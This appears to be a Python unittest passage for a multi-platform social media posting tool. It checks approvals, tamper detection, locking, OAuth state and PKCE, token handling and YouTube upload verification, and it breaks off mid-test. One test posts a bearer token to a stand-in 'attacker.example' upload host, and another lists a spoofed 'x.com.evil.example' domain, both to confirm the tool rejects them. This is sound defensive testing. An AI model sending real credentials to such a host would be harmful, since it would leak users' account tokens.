import copy
import hashlib
import json
import os
from pathlib import Path
import shutil
import sqlite3
import tempfile
import threading
import unittest
from unittest.mock import patch
import urllib.parse
import urllib.request

import sys
sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import core
from core import HTTP, Stop, Store, Vault, content_key, inspect_asset, json_bytes, lock, now, prepare_attachment, prepare_manual, public_url, sha256, validate_job, validate_payload
from auth import access_token, authorization_url, connect, refresh_all, save_token
from providers import instagram_continue, publish, verify


class FakeVault:
    def __init__(self, root, value=None):
        self.path = root / 'fake.dpapi'
        self.value = copy.deepcopy(value or {})

    def read(self):
        return copy.deepcopy(self.value)

    def put(self, key, value):
        self.value[key] = copy.deepcopy(value)


class FakeHTTP:
    def __init__(self, responses=()):
        self.responses = list(responses)
        self.calls = []

    def request(self, method, url, **kwargs):
        self.calls.append((method, url, kwargs))
        if not self.responses:
            raise AssertionError('Unexpected network call: ' + method)
        value = self.responses.pop(0)
        if isinstance(value, Exception):
            raise value
        return value

    def media_hash(self, url, expected_bytes, allowed):
        return hashlib.sha256(b'fixture-video').hexdigest()


class Workflow(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)
        self.asset = self.root / '日本語動画.mp4'
        self.asset.write_bytes(b'fixture-video')
        self.store = Store(self.root / 'jobs.sqlite')
        self.vault = FakeVault(self.root)
        self.payload = dict(platform='x', account='@fixture', text='日本語\n改行👇 #test',
                            **inspect_asset(self.asset, 'x', probe=False))
        original = inspect_asset
        self.probe = patch('core.inspect_asset', side_effect=lambda path, platform, **kw: original(path, platform, probe=False))
        self.probe.start()

    def tearDown(self):
        self.probe.stop()
        self.tmp.cleanup()

    def job(self, platform='x', **extra):
        payload = {**self.payload, 'platform': platform, **extra}
        if platform == 'youtube':
            payload = dict(payload, account=extra.get('account', 'UCfixture'), title='ゲーム紹介', privacy='private', made_for_kids=False, synthetic=extra.get('synthetic', False))
        jid = self.store.create(payload)
        self.store.approve(jid, 'unittest-only-not-real-authorization', now() + 3600, True)
        return jid

    def youtube_vault(self):
        return FakeVault(self.root, {'youtube': {'account': 'UCfixture', 'client_id': 'fake', 'client_secret': 'fake'},
            'youtube_token': {'access_token': 'SECRET', 'expires_at': now() + 3600}})

    def instagram_vault(self):
        return FakeVault(self.root, {'instagram': {'account': '123', 'username': 'fixture', 'api_version': 'v25.0',
            'approved_media_hosts': ['media.example.com']}, 'instagram_token': {'access_token': 'SECRET', 'issued_at': now() - 86400 * 3, 'expires_at': now() + 86400 * 30}})

    def test_dry_run_has_no_external_effect_or_staging(self):
        jid = self.job()
        http = FakeHTTP()
        result = prepare_manual(self.store, self.vault, http, jid, directory=self.root / 'attach')
        self.assertEqual(result['status'], 'dry_run')
        self.assertEqual(self.store.get(jid)['status'], 'approved')
        self.assertFalse((self.root / 'attach').exists())
        self.assertEqual(http.calls, [])

    def test_no_approval_blocks(self):
        jid = self.store.create(self.payload)
        with self.assertRaises(Stop):
            prepare_manual(self.store, self.vault, FakeHTTP(), jid)

    def test_expired_approval_blocks(self):
        jid = self.job()
        with patch('core.now', return_value=now() + 4000):
            with self.assertRaises(Stop):
                validate_job(self.store.get(jid))

    def test_changed_source_blocks(self):
        jid = self.job()
        self.asset.write_bytes(b'changed')
        with self.assertRaises(Stop):
            validate_job(self.store.get(jid))

    def test_payload_tampering_blocks(self):
        jid = self.job()
        with self.store.connect() as db:
            p = {**self.payload, 'text': 'tampered'}
            db.execute('UPDATE jobs SET payload=? WHERE id=?', (json.dumps(p), jid))
        with self.assertRaises(Stop):
            validate_job(self.store.get(jid))

    def test_duplicate_content_with_different_path_is_blocked(self):
        self.job()
        second = self.root / 'copy.mp4'
        shutil.copyfile(self.asset, second)
        with self.assertRaises(Stop):
            self.store.create({**self.payload, 'asset': str(second), 'account': 'FIXTURE'})

    def test_atomic_claim_across_two_connections(self):
        jid = self.job()
        self.store.claim(jid)
        second = Store(self.store.path)
        with self.assertRaises(Stop):
            second.claim(jid)

    def test_unknown_result_cannot_reapprove_or_cancel(self):
        jid = self.job()
        self.store.update(jid, 'unknown_result')
        with self.assertRaises(Stop):
            self.store.approve(jid, 'new', now() + 3600, True)
        with self.assertRaises(Stop):
            self.store.cancel(jid, True)

    def test_cancellation_shares_operation_lock(self):
        jid = self.job()
        with lock(self.root / (jid + '-operation.lock')):
            with self.assertRaises(Stop):
                self.store.cancel(jid, True)
        self.store.cancel(jid, True)
        with self.assertRaises(Stop):
            self.store.claim(jid)

    def test_attachment_replaces_old_with_exactly_one_identical_file(self):
        directory = self.root / 'attach'
        directory.mkdir()
        (directory / 'old.mp4').write_bytes(b'old')
        target = prepare_attachment(self.payload, directory)
        self.assertEqual(list(directory.iterdir()), [target])
        self.assertEqual(sha256(target), sha256(self.asset))

    def test_attachment_nested_directory_is_not_deleted(self):
        directory = self.root / 'attach'
        (directory / 'do-not-delete').mkdir(parents=True)
        with self.assertRaises(Stop):
            prepare_attachment(self.payload, directory)
        self.assertTrue((directory / 'do-not-delete').is_dir())

    def test_cover_is_approved_staged_and_mentioned(self):
        from core import inspect_cover, manual_message
        from browser_publish import trusted_prompt
        cover = self.root / 'a_cover.jpg'
        cover.write_bytes(b'\xff\xd8\xff' + b'cover')
        jid = self.job('tiktok', **inspect_cover(cover))
        payload = validate_job(self.store.get(jid))
        directory = self.root / 'attach'
        target = prepare_attachment(payload, directory)
        self.assertEqual({p.name for p in directory.iterdir()}, {target.name, 'a_cover.jpg'})
        self.assertEqual(target.suffix, '.mp4')
        self.assertIn('_cover.jpg', manual_message(payload))
        self.assertIn(str(directory / 'a_cover.jpg'), trusted_prompt(payload, target, 'reference'))
        self.assertNotIn('cover picture', trusted_prompt({**self.payload}, target, 'reference'))
        # The next post without a cover leaves no old cover behind.
        target = prepare_attachment(self.payload, directory)
        self.assertEqual(list(directory.iterdir()), [target])
        cover.write_bytes(b'\xff\xd8\xff' + b'other')
        with self.assertRaises(Stop):
            validate_job(self.store.get(jid))

    def test_cover_is_refused_for_x_and_for_other_files(self):
        from core import inspect_cover
        with self.assertRaises(Stop):
            inspect_cover(self.asset)
        with self.assertRaises(Stop):
            validate_payload({**self.payload, 'cover': 'C:/a.jpg', 'cover_sha256': '0'})

    def test_staging_source_is_rejected(self):
        directory = self.root / 'attach'
        directory.mkdir()
        source = directory / 'source.mp4'
        source.write_bytes(self.asset.read_bytes())
        with self.assertRaises(Stop):
            prepare_attachment({**self.payload, 'asset': str(source)}, directory)

    def test_manual_preparation_preserves_japanese_and_newlines(self):
        jid = self.job('tiktok')
        seen = []
        result = prepare_manual(self.store, self.vault, FakeHTTP(), jid, execute=True, directory=self.root / 'attach',
                                opener=lambda url: seen.append(url), copy_text=lambda text: seen.append(text), explorer=lambda p: None)
        self.assertEqual(seen[0], self.payload['text'])
        self.assertEqual(result['status'], 'awaiting_user_action')
        self.assertEqual(self.store.get(jid)['detail'], 'notification_not_configured')
        with self.assertRaises(Stop):
            prepare_manual(self.store, self.vault, FakeHTTP(), jid, execute=True)

    def test_x_intent_uses_encoded_exact_text(self):
        jid = self.job()
        seen = []
        prepare_manual(self.store, self.vault, FakeHTTP(), jid, execute=True, directory=self.root / 'attach', opener=seen.append, explorer=lambda p: None)
        self.assertEqual(urllib.parse.parse_qs(urllib.parse.urlsplit(seen[0]).query)['text'][0], self.payload['text'])

    def test_second_manual_job_does_not_replace_pending_asset(self):
        first = self.job()
        prepare_manual(self.store, self.vault, FakeHTTP(), first, execute=True, directory=self.root / 'attach', opener=lambda u: None, explorer=lambda p: None)
        second = self.job('tiktok')
        with self.assertRaises(Stop):
            prepare_manual(self.store, self.vault, FakeHTTP(), second, execute=True, directory=self.root / 'attach')
        self.assertEqual(self.store.get(second)['status'], 'approved')

    def test_manual_job_preserves_attachment_of_uncertain_browser_post(self):
        first = self.job()
        self.store.update(first, 'unknown_result', detail='browser_result_unknown_check_account')
        second = self.job('tiktok')
        with self.assertRaises(Stop):
            prepare_manual(self.store, self.vault, FakeHTTP(), second, execute=True, directory=self.root / 'attach')
        self.assertEqual(self.store.get(second)['status'], 'approved')

    def test_publication_confirmation_shares_lock_and_requires_real_checks(self):
        from uploader import main
        jid = self.job()
        self.store.update(jid, 'awaiting_user_action')
        args = ['confirm-publication', '--job', jid, '--url', 'https://x.com/fixture/status/123', '--account', '@fixture']
        with patch('uploader.Store', return_value=self.store):
            with self.assertRaises(Stop):
                main(args)
            args += ['--content-confirmed', '--media-confirmed']
            with lock(self.root / (jid + '-operation.lock')):
                with self.assertRaises(Stop):
                    main(args)
            self.assertEqual(main(args)['status'], 'completed')

    def test_notification_failure_keeps_user_wait_state(self):
        jid = self.job()
        vault = FakeVault(self.root, {'ntfy': {'server': 'https://ntfy.sh', 'topic': 'fixture-private-topic'}})
        prepare_manual(self.store, vault, FakeHTTP([Stop('offline')]), jid, execute=True, directory=self.root / 'attach', opener=lambda u: None, explorer=lambda p: None)
        self.assertEqual(self.store.get(jid)['detail'], 'notification_failed')

    def test_platform_url_account_mismatch_blocks(self):
        with self.assertRaises(Stop):
            public_url('x', '@fixture', 'https://x.com/other/status/123')
        self.assertEqual(public_url('x', '@fixture', 'https://x.com/fixture/status/123'), '123')

    def test_share_links_are_canonicalized(self):
        from core import canonical_public_url
        cases = [
            ('x', '@fixture', 'https://x.com/fixture/status/123?s=20&t=abc', 'https://x.com/fixture/status/123', '123'),
            ('x', '@fixture', 'https://twitter.com/Fixture/status/123', 'https://x.com/Fixture/status/123', '123'),
            ('tiktok', '@fixture', 'https://www.tiktok.com/@fixture/video/987?is_from_webapp=1', 'https://www.tiktok.com/@fixture/video/987', '987'),
            ('youtube', 'UCfixture', 'https://youtube.com/shorts/abcdefghijk?si=x', 'https://www.youtube.com/watch?v=abcdefghijk', 'abcdefghijk'),
            ('youtube', 'UCfixture', 'https://youtu.be/abcdefghijk', 'https://www.youtube.com/watch?v=abcdefghijk', 'abcdefghijk'),
            ('instagram', '1789', 'https://www.instagram.com/reel/C0de_x/?igsh=abc', 'https://www.instagram.com/reel/C0de_x/', 'C0de_x'),
        ]
        for platform, account, url, canonical, remote in cases:
            self.assertEqual(canonical_public_url(platform, account, url), (canonical, remote))
        for platform, url in (('x', 'https://x.com.evil.example/fixture/status/1'), ('x', 'http://x.com/fixture/status/1'),
                              ('youtube', 'https://www.youtube.com/watch?v=short'), ('instagram', 'https://www.instagram.com/otheruser/reel/ABC/'), ('tiktok', 'https://www.tiktok.com/@other/video/1')):
            with self.assertRaises(Stop):
                canonical_public_url(platform, '@fixture', url)

    def test_youtube_shorts_link_confirms_saved_api_video(self):
        from uploader import main
        jid = self.job('youtube')
        self.store.update(jid, 'uploaded_verified', remote_id='abcdefghijk', public_url='https://www.youtube.com/watch?v=abcdefghijk')
        base = ['confirm-publication', '--job', jid, '--account', 'UCfixture', '--content-confirmed', '--media-confirmed']
        with patch('uploader.Store', return_value=self.store):
            with self.assertRaises(Stop):
                main(base + ['--url', 'https://www.youtube.com/shorts/zzzzzzzzzzz'])
            result = main(base + ['--url', 'https://youtube.com/shorts/abcdefghijk?feature=share'])
        self.assertEqual(result['url'], 'https://www.youtube.com/watch?v=abcdefghijk')
        self.assertEqual(self.store.get(jid)['remote_id'], 'abcdefghijk')

    def test_x_share_link_with_query_is_stored_without_tracking(self):
        from uploader import main
        jid = self.job()
        self.store.update(jid, 'awaiting_user_action')
        with patch('uploader.Store', return_value=self.store):
            main(['confirm-publication', '--job', jid, '--url', 'https://x.com/fixture/status/123?s=46&t=tracking',
                  '--account', '@fixture', '--content-confirmed', '--media-confirmed'])
        self.assertEqual(self.store.get(jid)['public_url'], 'https://x.com/fixture/status/123')

    def test_unresolved_api_job_does_not_block_manual_attachment(self):
        youtube = self.job('youtube')
        self.store.update(youtube, 'unknown_result', detail='youtube_upload_session_start')
        jid = self.job()
        prepare_manual(self.store, self.vault, FakeHTTP(), jid, execute=True, directory=self.root / 'attach', opener=lambda u: None, explorer=lambda p: None)
        self.assertEqual(self.store.get(jid)['status'], 'awaiting_user_action')
        self.assertEqual(self.store.get(youtube)['status'], 'unknown_result')

    def test_signed_media_url_not_persistable(self):
        with self.assertRaises(Stop):
            validate_payload({**self.payload, 'platform': 'instagram', 'media_url': 'https://media.example.com/video.mp4?secret=TOKEN'})

    def test_youtube_requires_explicit_privacy_and_disclosures(self):
        with self.assertRaises(Stop):
            validate_payload({**self.payload, 'platform': 'youtube', 'title': 'title'})

    def test_x_length_uses_conservative_weight(self):
        with self.assertRaises(Stop):
            validate_payload({**self.payload, 'text': '日' * 141})

    def test_http_rejects_untrusted_upload_host_before_network(self):
        with self.assertRaises(Stop):
            HTTP().request('POST', 'https://attacker.example/upload', headers={'Authorization': 'Bearer SECRET'})

    def test_youtube_timeout_is_durable_unknown_no_second_upload(self):
        jid = self.job('youtube')
        http = FakeHTTP([({'items': [{'id': 'UCfixture'}]}, {}), ({}, {'Location': 'https://www.googleapis.com/upload/youtube/v3/videos?upload_id=SECRET'}), Stop('connection lost')])
        with self.assertRaises(Stop):
            publish(self.store, self.youtube_vault(), http, jid, execute=True)
        self.assertEqual(self.store.get(jid)['status'], 'unknown_result')
        writes = [x for x in http.calls if x[0] in ('PUT', 'POST')]
        self.assertEqual(len(writes), 2)
        with self.assertRaises(Stop):
            publish(self.store, self.youtube_vault(), http, jid, execute=True)
        self.assertEqual(len(http.calls), 3)
        self.assertNotIn('SECRET', self.store.path.read_bytes().decode('latin1'))

    def test_api_account_mismatch_stops_before_upload(self):
        jid = self.job('youtube')
        http = FakeHTTP([({'items': [{'id': 'wrong'}]}, {})])
        with patch('providers.request_reauth'):
            with self.assertRaises(Stop):
                publish(self.store, self.youtube_vault(), http, jid, execute=True)
        self.assertEqual([c[0] for c in http.calls], ['GET'])
        self.assertEqual(self.store.get(jid)['status'], 'blocked')

    def test_youtube_api_verified_does_not_claim_playback_completed(self):
        jid = self.job('youtube')
        p = self.store.get(jid)['payload']
        video = {'snippet': {'channelId': 'UCfixture', 'title': p['title'], 'description': p['text']},
                 'status': {'privacyStatus': 'private', 'uploadStatus': 'processed', 'selfDeclaredMadeForKids': False, 'containsSyntheticMedia': False}, 'processingDetails': {'processingStatus': 'succeeded'}}
        http = FakeHTTP([({'items': [{'id': 'UCfixture'}]}, {}), ({}, {'Location': 'https://www.googleapis.com/upload/youtube/v3/videos?upload_id=fake'}), ({'id': 'abcdefghijk'}, {}), ({'items': [video]}, {})])
        result = publish(self.store, self.youtube_vault(), http, jid, execute=True)
        self.assertEqual(result['status'], 'uploaded_verified')
        self.assertNotEqual(result['status'], 'completed')
        self.assertEqual(http.calls[1][2]['body']['status']['privacyStatus'], 'private')

    def test_youtube_translations_are_sent_with_the_upload_and_checked(self):
        from core import YOUTUBE_LANGUAGES, inspect_localizations
        path = Path(__file__).resolve().parents[1] / 'translations/guild_castle_war.json'
        texts = inspect_localizations(path)
        self.assertEqual(len(YOUTUBE_LANGUAGES), 83)
        self.assertNotEqual(texts['sw']['title'], texts['en']['title'])
        jid = self.job('youtube')
        base = self.store.get(jid)['payload']
        with self.store.connect() as db:
            db.execute('DELETE FROM jobs')
        payload = {**base, 'localizations': texts}
        jid = self.store.create(payload)
        self.store.approve(jid, 'fixture', now() + 100, True)
        video = {'snippet': {'channelId': 'UCfixture', 'title': base['title'], 'description': base['text']}, 'localizations': texts,
                 'status': {'privacyStatus': 'private', 'uploadStatus': 'processed', 'selfDeclaredMadeForKids': False},
                 'processingDetails': {'processingStatus': 'succeeded'}}
        channel = ({'items': [{'id': 'UCfixture'}]}, {})
        http = FakeHTTP([channel, ({}, {'Location': 'https://www.googleapis.com/upload/youtube/v3/videos?upload_id=fake'}),
                         ({'id': 'abcdefghijk'}, {}), ({'items': [video]}, {})])
        self.assertEqual(publish(self.store, self.youtube_vault(), http, jid, execute=True)['status'], 'uploaded_verified')
        self.assertIn('part=snippet,status,localizations', http.calls[1][1])
        body = http.calls[1][2]['body']
        self.assertEqual((body['snippet']['defaultLanguage'], len(body['localizations'])), ('ja', 83))
        missing = {**video, 'localizations': {k: v for k, v in texts.items() if k != 'zu'}}
        result = verify(self.store, self.youtube_vault(), FakeHTTP([channel, ({'items': [missing]}, {})]), jid)
        self.assertEqual(result['status'], 'verifying')

    def test_tiktok_and_instagram_captions_carry_the_main_languages(self):
        from core import CAPTION_LANGUAGES, inspect_localizations, multilingual_caption
        texts = inspect_localizations(Path(__file__).resolve().parents[1] / 'translations/guild_castle_war.json')
        caption = multilingual_caption('攻城戦！\n\n#Roblox #ゲーム開発', texts)
        self.assertTrue(caption.startswith('攻城戦！\n\nSiege the Castle'))
        self.assertTrue(caption.endswith('\n\n#Roblox #ゲーム開発'))
        self.assertEqual(len(caption.split('\n\n')[1].split('\n')), len(CAPTION_LANGUAGES))
        for platform in ('tiktok', 'instagram'):
            validate_payload({**self.payload, 'platform': platform, 'text': caption})

    def test_incomplete_or_misplaced_translations_are_refused(self):
        from core import inspect_localizations
        path = self.root / 'texts.json'
        path.write_text(json.dumps({'en': {'title': 'a', 'description': 'b'}}), encoding='utf-8')
        with self.assertRaisesRegex(Stop, 'en-GB'):
            inspect_localizations(path)
        with self.assertRaises(Stop):
            validate_payload({**self.payload, 'localizations': {}})

    def cover_job(self):
        from core import inspect_cover
        cover = self.root / 'a_cover.jpg'
        cover.write_bytes(b'\xff\xd8\xff' + b'cover')
        jid = self.job('youtube', **inspect_cover(cover))
        p = self.store.get(jid)['payload']
        video = {'snippet': {'channelId': 'UCfixture', 'title': p['title'], 'description': p['text']},
                 'status': {'privacyStatus': 'private', 'uploadStatus': 'processed', 'selfDeclaredMadeForKids': False},
                 'processingDetails': {'processingStatus': 'succeeded'}}
        return jid, cover, ({'items': [video]}, {})

    def test_youtube_cover_is_sent_once_after_processing(self):
        jid, cover, ready = self.cover_job()
        channel = ({'items': [{'id': 'UCfixture'}]}, {})
        waiting = copy.deepcopy(ready)
        waiting[0]['items'][0]['status']['uploadStatus'] = 'uploaded'
        waiting[0]['items'][0]['processingDetails']['processingStatus'] = 'processing'
        http = FakeHTTP([channel, ({}, {'Location': 'https://www.googleapis.com/upload/youtube/v3/videos?upload_id=fake'}),
                         ({'id': 'abcdefghijk'}, {}), waiting, ready, ({'items': [{}]}, {})])
        with patch('providers.time.sleep') as sleep:
            result = publish(self.store, self.youtube_vault(), http, jid, execute=True, wait=60)
        self.assertEqual((result['status'], result['cover'], sleep.call_count), ('uploaded_verified', 'set', 1))
        method, url, kwargs = http.calls[-1]
        self.assertEqual((method, url), ('POST', 'https://www.googleapis.com/upload/youtube/v3/thumbnails/set?videoId=abcdefghijk'))
        self.assertEqual(kwargs['data'], cover.read_bytes())
        # Checking again, also after completion, never sends the cover again.
        for status in ('uploaded_verified', 'completed'):
            self.store.update(jid, status, detail=self.store.get(jid)['detail'] if status != 'completed' else 'account_content_playback_confirmed')
            again = FakeHTTP([channel, ready])
            verify(self.store, self.youtube_vault(), again, jid)
            self.assertTrue(all(c[0] == 'GET' for c in again.calls))

    def test_youtube_cover_failure_keeps_the_posted_video_and_can_be_retried(self):
        jid, cover, ready = self.cover_job()
        channel = ({'items': [{'id': 'UCfixture'}]}, {})
        self.store.update(jid, 'processing', remote_id='abcdefghijk', public_url='https://www.youtube.com/watch?v=abcdefghijk')
        result = verify(self.store, self.youtube_vault(), FakeHTTP([channel, ready, Stop('API HTTP 403')]), jid)
        self.assertEqual((result['status'], result['cover']), ('uploaded_verified', 'not_set'))
        self.assertEqual(result['cover_to_set_in_youtube_studio'], str(cover.resolve()))
        original = cover.read_bytes()
        cover.write_bytes(b'\xff\xd8\xff' + b'other')
        result = verify(self.store, self.youtube_vault(), FakeHTTP([channel, ready]), jid)  # changed: not sent
        self.assertEqual(result['cover'], 'not_set')
        cover.write_bytes(original)
        result = verify(self.store, self.youtube_vault(), FakeHTTP([channel, ready, ({'items': [{}]}, {})]), jid)
        self.assertEqual(result['cover'], 'set')

    def test_youtube_list_omits_synthetic_flag_without_blocking_completed_upload(self):
        for synthetic in (False, True):
            jid = self.job('youtube', synthetic=synthetic)
            payload = self.store.get(jid)['payload']
            self.store.update(jid, 'verifying', remote_id='abcdefghijk', public_url='https://www.youtube.com/watch?v=abcdefghijk')
            video = {'snippet': {'channelId': payload['account'], 'title': payload['title'], 'description': payload['text']},
                     'status': {'privacyStatus': 'private', 'uploadStatus': 'processed', 'selfDeclaredMadeForKids': False},
                     'processingDetails': {'processingStatus': 'succeeded'}}
            http = FakeHTTP([({'items': [{'id': 'UCfixture'}]}, {}), ({'items': [video]}, {})])
            result = verify(self.store, self.youtube_vault(), http, jid)
            self.assertEqual(result['status'], 'uploaded_verified')
            self.assertTrue(all(call[0] == 'GET' for call in http.calls))
            self.assertIn('synthetic_sent_not_readable', self.store.get(jid)['detail'])

    def test_youtube_explicit_disclosure_mismatch_stays_unverified(self):
        jid = self.job('youtube', synthetic=True)
        payload = self.store.get(jid)['payload']
        self.store.update(jid, 'verifying', remote_id='abcdefghijk')
        video = {'snippet': {'channelId': payload['account'], 'title': payload['title'], 'description': payload['text']},
                 'status': {'privacyStatus': 'private', 'uploadStatus': 'processed', 'selfDeclaredMadeForKids': False, 'containsSyntheticMedia': False},
                 'processingDetails': {'processingStatus': 'succeeded'}}
        http = FakeHTTP([({'items': [{'id': 'UCfixture'}]}, {}), ({'items': [video]}, {})])
        self.assertEqual(verify(self.store, self.youtube_vault(), http, jid)['status'], 'verifying')
        self.assertEqual(self.store.get(jid)['detail'], 'disclosure_not_confirmed')

    def test_instagram_requires_media_hosting_without_upload(self):
        jid = self.job('instagram', account='123')
        with self.assertRaises(Stop):
            publish(self.store, self.instagram_vault(), FakeHTTP(), jid, execute=True)
        self.assertEqual(self.store.get(jid)['status'], 'approved')

    def test_ntfy_json_preserves_japanese_and_does_not_put_topic_in_job(self):
        jid = self.job()
        vault = FakeVault(self.root, {'ntfy': {'server': 'https://ntfy.sh', 'topic': 'fixture-private-topic'}})
        http = FakeHTTP([({'id': 'notification'}, {})])
        prepare_manual(self.store, vault, http, jid, execute=True, directory=self.root / 'attach', opener=lambda u: None, explorer=lambda p: None)
        self.assertEqual(self.store.get(jid)['status'], 'notified')
        self.assertIn('準備ができました', http.calls[0][2]['body']['message'])
        self.assertTrue(http.calls[0][2]['body']['title'].startswith('[SNS投稿]'))
        self.assertEqual(http.calls[0][2]['body']['tags'], ['loudspeaker'])
        self.assertNotIn(b'fixture-private-topic', self.store.path.read_bytes())

    def test_history_import_blocks_reposting_completed_design_draft(self):
        from history import import_design_history
        design = self.root / 'design.md'
        design.write_text(f'''### 3-1 X投稿（2026-12-06公開済み）
{self.payload['text']}

添付：{self.asset}
公開先は @fixture、公開URL：https://x.com/fixture/status/123 。
### 3-2 後続
SHA256一致：{self.payload['asset_sha256']}
''', encoding='utf-8')
        result = import_design_history(self.store, design)
        self.assertEqual(self.store.get(result['job'])['status'], 'completed')
        self.assertEqual(import_design_history(self.store, design)['status'], 'history_already_imported')
        with self.assertRaises(Stop):
            self.store.create(self.payload)

    @unittest.skipUnless(os.name == 'nt', 'Windows PowerShell encoding')
    def test_windows_utf8_stdin_reader_preserves_japanese_without_clipboard_change(self):
        import subprocess
        script = '[Console]::InputEncoding = [Text.UTF8Encoding]::new($false); $inputText = [Console]::In.ReadToEnd(); [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($inputText))'
        result = subprocess.run(['powershell.exe', '-NoProfile', '-NonInteractive', '-Command', script], input=self.payload['text'].encode('utf-8'), capture_output=True, check=True)
        import base64
        self.assertEqual(base64.b64decode(result.stdout.strip()).decode('utf-8'), self.payload['text'])

    def test_instagram_continue_is_guarded_even_if_called_directly(self):
        jid = self.job('instagram', account='123')
        self.store.update(jid, 'unknown_result', remote_id='111', detail='instagram_publish_requested')
        with self.assertRaises(Stop):
            instagram_continue(self.store, jid, self.store.get(jid)['payload'], {}, 'SECRET', FakeHTTP(), allow_publish=True)

    def test_publish_and_verify_share_lock(self):
        jid = self.job('youtube')
        with lock(self.root / (jid + '-operation.lock')):
            with self.assertRaises(Stop):
                publish(self.store, self.youtube_vault(), FakeHTTP(), jid, execute=True)
            with self.assertRaises(Stop):
                verify(self.store, self.youtube_vault(), FakeHTTP(), jid)

    def test_expired_instagram_requires_reauth_without_refresh_request(self):
        vault = self.instagram_vault()
        vault.value['instagram_token']['expires_at'] = now() - 1
        http = FakeHTTP()
        with self.assertRaises(Stop):
            access_token('instagram', vault, http)
        self.assertEqual(http.calls, [])

    def test_instagram_early_refresh_skips_before_24_hours(self):
        vault = self.instagram_vault()
        vault.value['instagram_token']['issued_at'] = now()
        self.assertEqual(access_token('instagram', vault, FakeHTTP(), force=True), 'SECRET')

    def test_youtube_refresh_preserves_refresh_token(self):
        vault = self.youtube_vault()
        vault.value['youtube_token'].update(expires_at=now()-1, refresh_token='REFRESH')
        http = FakeHTTP([({'access_token': 'NEW', 'expires_in': 3600}, {}), ({'items': [{'id': 'UCfixture'}]}, {})])
        self.assertEqual(access_token('youtube', vault, http), 'NEW')
        self.assertEqual(vault.read()['youtube_token']['refresh_token'], 'REFRESH')

    def test_retired_instagram_api_blocks_publish_and_continue_before_network(self):
        import uploader
        jid = self.job('instagram', account='123')
        http = FakeHTTP()
        for state in ('approved', 'processing', 'unknown_result', 'awaiting_user_action'):
            self.store.update(jid, state, remote_id='111', detail='instagram_container')
            with self.subTest(state=state):
                with self.assertRaises(Stop):
                    publish(self.store, self.instagram_vault(), http, jid, execute=True)
                with self.assertRaises(Stop):
                    verify(self.store, self.instagram_vault(), http, jid, continue_publish=True)
                with patch('uploader.Store', return_value=self.store), self.assertRaises(Stop):
                    uploader.main(['verify', '--job', jid, '--continue-publish'])
                self.assertEqual(self.store.get(jid)['status'], state)
        self.assertEqual(http.calls, [])

    def test_refresh_ignores_saved_instagram_credentials_without_reauth(self):
        vault = self.instagram_vault()
        vault.value['instagram_token']['expires_at'] = now() - 1
        http = FakeHTTP()
        with patch('auth.request_reauth') as reauth:
            result = refresh_all(vault, http, execute=True, store=self.store)
        self.assertEqual(result, {'youtube': 'not_configured'})
        self.assertEqual(http.calls, [])
        reauth.assert_not_called()
        self.assertNotIn('instagram', {r['provider'] for r in self.store.health()})

    def test_refresh_without_configuration_does_not_open_browser(self):
        http = FakeHTTP()
        result = refresh_all(self.vault, http, execute=True)
        self.assertEqual(result, {'youtube': 'not_configured'})
        self.assertEqual(http.calls, [])

    def test_refresh_health_persists_only_status_and_expiry(self):
        vault = self.youtube_vault()
        refresh_all(vault, FakeHTTP(), execute=True, store=self.store)
        health = {r['provider']: r for r in self.store.health()}
        self.assertEqual(health['youtube']['status'], 'valid_or_refreshed')
        self.assertEqual(health['youtube']['expires'], vault.read()['youtube_token']['expires_at'])
        self.assertNotIn('instagram', health)
        self.assertNotIn(b'SECRET', self.store.path.read_bytes())

    def test_google_authorization_has_state_pkce_minimal_scopes(self):
        url = authorization_url('youtube', {'client_id': 'id', 'client_secret': 'secret', 'account': 'UCfixture'}, 'http://127.0.0.1:1234/callback', 'state123', 'verifier123')
        values = urllib.parse.parse_qs(urllib.parse.urlsplit(url).query)
        self.assertEqual(values['state'], ['state123'])
        self.assertEqual(values['code_challenge_method'], ['S256'])
        self.assertNotIn('secret', url)

    def test_oauth_receiver_rejects_wrong_state_then_accepts_matching_state(self):
        self.vault.value['youtube'] = {'client_id': 'id', 'client_secret': 'secret', 'account': 'UCfixture'}
        workers = []
        callback_checks = []
        def opener(url):
            values = urllib.parse.parse_qs(urllib.parse.urlsplit(url).query)
            redirect = values['redirect_uri'][0]
            def callback():
                try:
                    urllib.request.urlopen(redirect + '?code=FAKE&state=wrong', timeout=5)
                except urllib.error.HTTPError as e:
                    callback_checks.append(e.code)
                with urllib.request.urlopen(redirect + '?' + urllib.parse.urlencode({'code': 'FAKE', 'state': values['state'][0]}), timeout=5) as r:
                    callback_checks.append(r.status)
            worker = threading.Thread(target=callback)
            workers.append(worker)
            worker.start()
        http = FakeHTTP([({'access_token': 'ACCESS', 'refresh_token': 'REFRESH', 'expires_in': 3600}, {}), ({'items': [{'id': 'UCfixture'}]}, {})])
        result = connect('youtube', self.vault, http, opener=opener, timeout=10)
        for worker in workers:
            worker.join(5)
        self.assertEqual(callback_checks, [400, 200])
        self.assertEqual(result['status'], 'connected')
        self.assertFalse(result['post_resumed'])

    def test_oauth_receiver_keeps_localhost_redirect_name_and_rejects_remote_hosts(self):
        self.vault.value['youtube'] = {'client_id': 'id', 'client_secret': 'secret', 'account': 'UCfixture',
                                       'redirect_uri': 'http://localhost:0/callback'}
        seen = []
        def opener(url):
            values = urllib.parse.parse_qs(urllib.parse.urlsplit(url).query)
            seen.append(values['redirect_uri'][0])
        with self.assertRaises(Stop):
            connect('youtube', self.vault, FakeHTTP([]), opener=opener, timeout=1)
        self.assertTrue(seen[0].startswith('http://localhost:'))
        self.vault.value['youtube']['redirect_uri'] = 'https://example.com:8443/callback'
        with self.assertRaises(Stop):
            connect('youtube', self.vault, FakeHTTP([]), opener=opener, timeout=1)
        self.assertEqual(len(seen), 1)

    def test_instagram_is_prepared_like_tiktok(self):
        jid = self.job('instagram', account='fixture_user')
        opened, copied, http = [], [], FakeHTTP([({'id': 'n'}, {})])
        vault = FakeVault(self.root, {'ntfy': {'server': 'https://ntfy.sh', 'topic': 'fixture-private-topic'}})
        prepare_manual(self.store, vault, http, jid, execute=True, directory=self.root / 'attach',
                       opener=opened.append, copy_text=copied.append, explorer=lambda p: None)
        self.assertEqual(opened, ['https://www.instagram.com/'])
        self.assertEqual(copied, [self.payload['text']])
        self.assertIn('Instagram', http.calls[0][2]['body']['message'])
        self.assertEqual(self.store.get(jid)['status'], 'notified')

    def test_reddit_requires_subreddit_and_single_line_title(self):
